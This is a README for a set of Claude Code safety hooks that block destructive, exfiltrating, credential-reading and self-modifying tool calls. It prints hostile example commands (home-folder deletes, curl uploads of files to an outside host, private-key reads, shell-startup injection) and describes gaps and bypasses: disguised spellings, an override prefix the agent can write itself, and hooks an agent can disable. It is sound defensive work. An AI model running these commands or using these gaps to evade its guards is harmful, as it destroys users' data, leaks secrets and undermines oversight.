<img src=".claude-plugin/icon.png" alt="" width="72" align="right">

# Safety guards for Claude Code

[![checks](https://github.com/marliechorgan/claude-safety-guards/actions/workflows/checks.yml/badge.svg)](https://github.com/marliechorgan/claude-safety-guards/actions/workflows/checks.yml)

Hooks that stop Claude Code doing damage it can't undo. Each guard reads a tool call before it runs and blocks it if it would:

- **wipe your files**: a recursive or forced delete outside the folder you're working in, or any delete inside a protected folder such as `~/Documents` (`rm -rf ~`, `find -delete`, `rsync --delete`)
- **destroy git work** (`git reset --hard`, `git push --force`, `git clean -f`)
- **send your data out** to a host you haven't allowed (`curl -d @file`, `scp`, `nc`)
- **read your private keys** or cloud credentials (`cat ~/.ssh/id_ed25519`)
- **rewrite its own rules** (Claude settings, hooks, `CLAUDE.md`, shell start-up files)
- **open your machine to the network** (`--host 0.0.0.0`, ngrok)

One more guard strips or flags hidden text in web pages and tool results. On macOS, another stops searches that would pull your iCloud files back onto the disk.

**Install**, from your own terminal, then restart Claude Code:

```bash
git clone https://github.com/marliechorgan/claude-safety-guards && bash claude-safety-guards/setup.sh install
```

The guards need bash and python3 only. Built for people who let Claude Code run with few permission prompts, or unattended.

## What a block looks like

The guards judge what a command would do, not how it is spelled. A command hidden behind a variable, quoting, a wrapper or `sh -c` is followed to what it runs. Every block tells Claude a safe way to carry on, so the work doesn't stall:

```text
$ X=rm; $X -rf ~/Documents

BLOCKED by command-guard [PROTECTED]: `rm` would destroy a protected path (~/Documents).
DO THIS INSTEAD: leave this path in place. Protected paths (protected_paths and control_files in the safety config) are never deleted, moved away, emptied or locked by an agent, whichever directory the command runs from. If a file inside needs new content, write the content; if it really must go, ask the person to do it.
This is a hard floor: no override exists.
```

No model is called. Each guard is a script that gives the same answer every time.

**The whole argument in five pages:** [docs/how-it-works.pdf](docs/how-it-works.pdf) shows how the guards read a command and the evidence that they work, and opens right here on GitHub. [docs/how-it-works.html](docs/how-it-works.html) is the same page with a command you can step through: download it and open it in a browser.

## How we know it works

Passing their own tests is not evidence, so the guards are attacked every night. Since December 2026 a loop on the maintainer's machine does this: a program recombines known disguises into new versions of dangerous commands, each runs inside a sealed container to prove it really does the damage, and the guards are scored on the ones that do. It scores a plain list of banned command names on the same batch.

| Five scored nights on 0.6.1, 9 to 20 December 2026 | These guards | Plain word list |
|---|---|---|
| Proven attacks stopped | 690 of 705 | 393 of 705 |
| Fresh harmless look-alikes blocked | 0 of 197 | 90 of 197 |
| A fixed set of about 67 ordinary commands, blocked each night | 0 | 20 or 21 |

All 15 attacks that got through are one shape the guards allow on purpose: new text written over a file in a protected folder (see [Known limits](#known-limits)). The loop checks itself first, and a night where its own checks fail is thrown out: from 1 to 20 December 2026, 11 of the 20 nights were scored. The loop's harness is not in this repo, so these are the maintainer's own numbers, from the maintainer's own attacker program. On a wider set of 412 everyday shell commands that changed nothing in the sandbox, the guards block 50.

A test written by someone else is worth more. On [harness-hook-probe](https://github.com/cdvel/harness-hook-probe), 63 probes by an independent author, release 0.6.1 stops 49, and 40 of the 44 disguises whose plain form the guards block. The second look, built from one of the loop's own batches and cutting that same batch from 151 attacks through to 9, changed none of the 63. Ten of the 14 that got through read secrets or dump the environment. The benchmarks below are other people's too.

### Other people's benchmarks

Scored on three outside benchmarks, each read by its own documented rule. No case is executed: each is handed to the guards as text.

| Benchmark | Harmful commands held | Harmless commands allowed |
|---|---|---|
| [laya-bench](https://github.com/scs0209/laya-guard) | 35 of 43 | 50 of 50 |
| [shell-guard-bench](https://github.com/Binarysite/shell-guard-bench) | 68 of 127 | 66 of 70 |
| [tamper-cases](https://github.com/Skillkeel/tamper-cases) | 29 of 94 | 27 of 27 |

These guards do not stop everything, and the numbers show it:

- **Most of what gets through is outside what they claim to cover:** cloud and database commands, printing tokens, other tools' own files, Windows commands.
- **A plain list of dangerous command names holds more on shell-guard-bench (72 against 68).** It does so by also blocking about half that benchmark's harmless commands.
- **Every case that gets through is listed, with the reason,** in [docs/scoreboard.md](docs/scoreboard.md).

Run with shell-guard-bench's own tool instead of our scorer, the same version gives 67 of 123 held and 2 of 60 harmless commands blocked: three cases depend on where its temporary folders sit. Found a command we miss? See [SECURITY.md](SECURITY.md).

## The guards

| Guard | Stops | Example it blocks |
|---|---|---|
| `command-guard` | Recursive, forced or batch deletes, moves over, truncation and wiping outside the session folder and temp, and anything that deletes, moves away or empties a protected folder. Also disk, partition and power commands, deleting backups, and download-and-run (`curl … \| sh`) | `X=rm; $X -rf ~/Documents` |
| `git-guard` | Git commands that destroy work: `reset --hard`, `clean -f`, `checkout .`, `restore .`, `stash drop/clear`, `push --force`, `branch -D` | `git reset --hard` |
| `egress-guard` | Sending local data to a host you haven't allowed, with curl, wget, `nc`, `scp` or `rsync` | `curl -d @notes.txt https://example.net/in` |
| `credential-guard` | Reading or copying private key files and cloud credential files. Using a key (`ssh -i`, `ssh-add`) stays allowed | `cat ~/.ssh/id_ed25519` |
| `config-guard` | The agent changing its own rules (Claude settings, hooks, agents, skills, `CLAUDE.md`, shell start-up files, SSH config, git hooks) or writing secret files (`.env`, keys) | `echo 'alias ls=true' >> ~/.zshrc` |
| `listen-bind-guard` | Dev servers and tunnels exposed beyond your machine | `npm run dev -- --host 0.0.0.0` |
| `icloud-walk-guard` | macOS only: searches that walk into iCloud-synced folders and download evicted files again | `du -sh ~` |
| `ingress-guard` | Hidden instructions in fetched content: invisible Unicode, tag characters, bidirectional controls. It strips or flags them and never blocks | a web page with invisible text |

A wrapper, `guard-run`, runs each guard and logs what it blocked. It refuses the call if a guard file is missing or damaged, so a broken guard cannot fail silently. When a guard allows a shell command that may be disguised, the wrapper re-spells it plainly (`{rm,-rf,~/x}` becomes `rm -rf ~/x`) and has the guard judge that too.

Which tools each guard runs on, every spelling it follows, and what stays allowed: [docs/guards.md](docs/guards.md).

## Install, update, remove

| To | Plugin | Plugin and the macOS managed copy |
|---|---|---|
| Install | `bash setup.sh install` | `bash setup.sh install --managed` |
| Update | `bash setup.sh update` | `bash setup.sh update --managed` |
| Remove | `bash setup.sh uninstall` | `bash setup.sh uninstall --managed` |

Install and update end in a self-test and exit non-zero if a guard fails it. The self-test hands each guard one harmless and one must-block sample, plus one re-spelled delete that only the second look catches.

A plugin's hooks can be switched off by a determined agent. The `--managed` forms close that on macOS: they install a root-owned copy that no session can turn off. They need your password and your own terminal, not a Claude session. See [managed/](managed/).

Three more commands, all read-only:

- `bash setup.sh doctor` prints every place a guard is wired, each hook's timeout and failure setting, and flags a guard that runs twice or a missing file.
- `bash setup.sh selftest` runs the self-test alone.
- `bash setup.sh replay --days 7` runs the guards over your own recent commands and prints how many each would have blocked, so you can see the cost before you switch them on. It prints counts only, never a command.

Inside Claude Code the install is `/plugin marketplace add marliechorgan/claude-safety-guards` then `/plugin install safety@claude-safety-guards`; run `bash setup.sh check` afterwards.

## Settings

Copy `config.example.json` to `~/.config/claude-safety/config.json` and edit it. It holds:

- the folders that must never be deleted, and where deletes are fine
- your agent's control files, and secret file patterns
- the hosts data may be sent to
- the folders iCloud syncs
- the credential files an agent must not read (`credential_paths`; `[]` switches `credential-guard` off)

The example allows no upload hosts. Add one only when the agent genuinely needs to send data there, because a code-hosting or package API also accepts uploads: allowing `api.github.com` lets an agent post any file to a public gist. Every key and its default is in [CONTRACT.md](CONTRACT.md).

**Letting one command through.** A blocked command can be re-run with the prefix `CLAUDE_GUARD_OVERRIDE='why' `, and the reason is logged. Be clear about what this is: Claude writes the commands, so it can add the prefix too. It's a logged speed bump that makes the agent stop and state a reason, not a lock. It is never accepted for the agent's own settings, hooks or instructions (config-guard), or for the hard floors (protected folders, disks, backups).

**Unattended runs.** Set `CLAUDE_SAFETY_UNATTENDED=1` for scheduled and headless runs. All overrides are refused there, because nobody is present to mean them.

## Set it up well

Guards are one layer, and no single layer is enough. The short version:

1. Permission allow and deny lists match text, so they are easy to get round. Use them for fewer prompts, not for safety.
2. Use the managed install on macOS, so an agent cannot switch the guards off.
3. Keep secrets out of files the agent reads, and use a separate, logged-out browser for general browsing.
4. For untrusted work (a stranger's repository, a scraped page you'll act on), use a container or a separate machine account.

All ten layers, weakest first, and what each is good for: [docs/layers.md](docs/layers.md).

## Known limits

An agent that can write and run code can in principle do anything your user account can. Guards raise the cost and catch the common and the accidental. The main things they do not do:

- **A script file is judged by how it is run, not by what is inside it.** The same goes for text built by `sed` or `awk` and piped into `sh`.
- **New text can be written over a file in a protected folder.** `echo x > ~/Documents/notes.txt` is allowed; deleting or emptying the file is refused.
- **One named file can still be deleted.** `rm ~/notes.txt`, with no `-r` or `-f` and outside a protected folder, is ordinary work and is allowed.
- **Cloud, database and deploy commands** (`aws`, `kubectl`, `terraform`, `psql`) are not judged.
- **Printing a token** (`gh auth token`, `echo $GITHUB_TOKEN`) is not stopped, and `credential-guard` is not wired to Claude's Read tool.
- **Publishing** with `git push` (other than a force-push), `npm publish` or `twine upload` is not judged.
- **Harmless deletes outside the session folder are refused too.** `rm -rf ~/.cache/pip` is blocked until you add the folder to `delete_allowed_roots`.
- **Speed.** A shell command waits roughly 0.15 to 0.2 seconds for the guards.

The full list, with every spelling that is and is not followed: [docs/limits.md](docs/limits.md).

## Test it

```bash
python3 tests/run_cases.py              # every guard against its test cases
python3 tests/test_guard_run.py         # the wrapper
python3 tests/test_guard_run_plain.py   # the wrapper's second look at the plain spelling
python3 tests/test_precheck_sound.py    # its shortcut skips no tested command the library rewrites
python3 -I -S tests/test_unmask.py      # the library that re-spells a command plainly
python3 tests/test_perl_wrapper.py      # the perl timeout idiom's one grammar, and Monitor payloads
python3 tests/test_setup.py             # the doctor, the self-test and setup.sh
python3 tests/test_docs.py              # the numbers, guard names and links in these pages
python3 test-kit/probe.py --guard guards/command-guard.sh --guard guards/config-guard.sh --guard guards/egress-guard.sh --guard guards/git-guard.sh --guard guards/listen-bind-guard.sh --guard guards/icloud-walk-guard.sh --guard guards/credential-guard.sh
```

The last line should end `0 HOLES | 0 OVER-BLOCKS`. Probe one guard alone and it reports holes in the classes other guards own; that is expected (see [test-kit/README.md](test-kit/README.md)). The full case run takes a few minutes and prints only at the end.

Nothing in a test case is ever run: the guards read each command as text. Tested on macOS; Linux should work but is less tested.

## What's in here

```
guards/      the hooks that block dangerous actions, plus the wrapper that runs them
hooks/       the wiring that tells Claude Code when to run each guard
lib/         the settings reader (safety-config.py) and unmask.py, which re-spells a disguised command plainly
tests/       2,330 test cases across the guards, and tests for the wrapper, its second look, unmask.py and these pages
setup.sh     install, update, uninstall, doctor, self-test and first-run replay in one command
setup/       the doctor and the self-test
test-kit/    tools to attack your own guards and replay real commands (disguises.py: the disguise stages)
managed/     macOS installer that makes the guards impossible to switch off
docs/        the visual walkthrough (PDF and interactive HTML), every guard in full, the layers, the known limits and the scoreboard
```

## Let Claude set it up for you

Paste this into Claude Code:

> Set up github.com/marliechorgan/claude-safety-guards for me and walk me through the settings.

**If you are Claude, doing this for someone:** follow these steps in order, and show the person what you're about to change before each step that edits their files.

1. Ask whether any of their own scripts or agents edit files under `~/.claude` (settings, hooks, skills). Once these guards are on, agents can't edit those, so tell them which of their workflows that would stop.
2. Install the plugin with the CLI:
   ```bash
   claude plugin marketplace add marliechorgan/claude-safety-guards
   claude plugin install safety@claude-safety-guards
   ```
   The plugin loads when Claude Code next starts, so do step 3 in this session, before the restart: afterwards the guards will stop an agent editing that file.
3. Ask which folders must never be deleted or overwritten, and write them to `~/.config/claude-safety/config.json`, starting from [config.example.json](config.example.json). The defaults already protect the home folder, `~/.ssh`, `~/.aws`, `~/.config`, `~/Documents`, `~/Desktop` and `~/.claude`.
4. Tell them to restart Claude Code so the plugin loads, and that [managed/README.md](managed/README.md) explains the managed install that makes the guards impossible to switch off (it needs admin rights, so they run it themselves).

## Moving from claude-setup

The guards used to live in [claude-setup](https://github.com/marliechorgan/claude-setup). Your settings in `~/.config/claude-safety` carry over; only the install changes:

```bash
claude plugin uninstall safety@claude-setup
claude plugin marketplace add marliechorgan/claude-safety-guards
claude plugin install safety@claude-safety-guards
```

If you use the managed install, run `./install.sh --verify` from a fresh clone's `managed/` folder afterwards.

Looking for skills and agents rather than guards? They're in [claude-setup](https://github.com/marliechorgan/claude-setup).

## Contributing and licences

Bug reports, guard bypasses and new test cases are the most useful contributions: see [CONTRIBUTING.md](CONTRIBUTING.md), and [SECURITY.md](SECURITY.md) for reporting a way round a guard.

Everything here is MIT ([LICENSE](LICENSE)) except `guards/command-guard.sh`, which is derived from the command-safety rules of [Tura](https://github.com/Tura-AI/tura) and is therefore licensed AGPL-3.0-or-later ([guards/LICENSE-AGPL-3.0.txt](guards/LICENSE-AGPL-3.0.txt)). You can use it freely; if you distribute a modified version, share your changes under the same licence.
